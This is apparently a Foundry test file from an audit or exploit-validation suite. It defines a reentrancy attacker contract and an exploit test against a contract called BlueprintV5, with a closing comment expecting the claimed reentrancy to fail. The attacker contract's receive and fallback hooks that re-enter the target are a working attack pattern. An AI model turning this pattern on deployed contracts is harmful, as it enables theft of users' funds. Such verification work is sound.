// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract ReentrantWorker_9001_L03_r2 {
    BlueprintV5 public bp;
    bytes32 public pid;
    bytes32 public rid;
    uint256 public reenterCount;
    bool public inAttack;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
    }

    function attack(bytes32 _pid, bytes32 _rid) external {
        pid = _pid;
        rid = _rid;
        inAttack = true;
        bp.submitDeploymentRequest(_pid, _rid);
        inAttack = false;
    }

    receive() external payable {
        if (inAttack) {
            reenterCount++;
            bp.submitDeploymentRequest(pid, rid);
        }
    }

    fallback() external payable {
        if (inAttack) {
            reenterCount++;
            bp.submitDeploymentRequest(pid, rid);
        }
    }
}

contract Exploit_9001_L03_r2 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        address attacker = address(0xA77AC);
        _attacker(attacker);

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("flashloan-project");
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );

        ReentrantWorker_9001_L03_r2 worker = new ReentrantWorker_9001_L03_r2(blueprint);
        _attacker(address(worker));

        worker.attack(pid, reqId);

        // Harmful outcome claimed: fallback re-enters submitDeploymentRequest.
        // submitDeploymentRequest makes no external call, so this must fail.
        assertGt(worker.reenterCount(), 0, "no reentrancy occurred");
    }
}

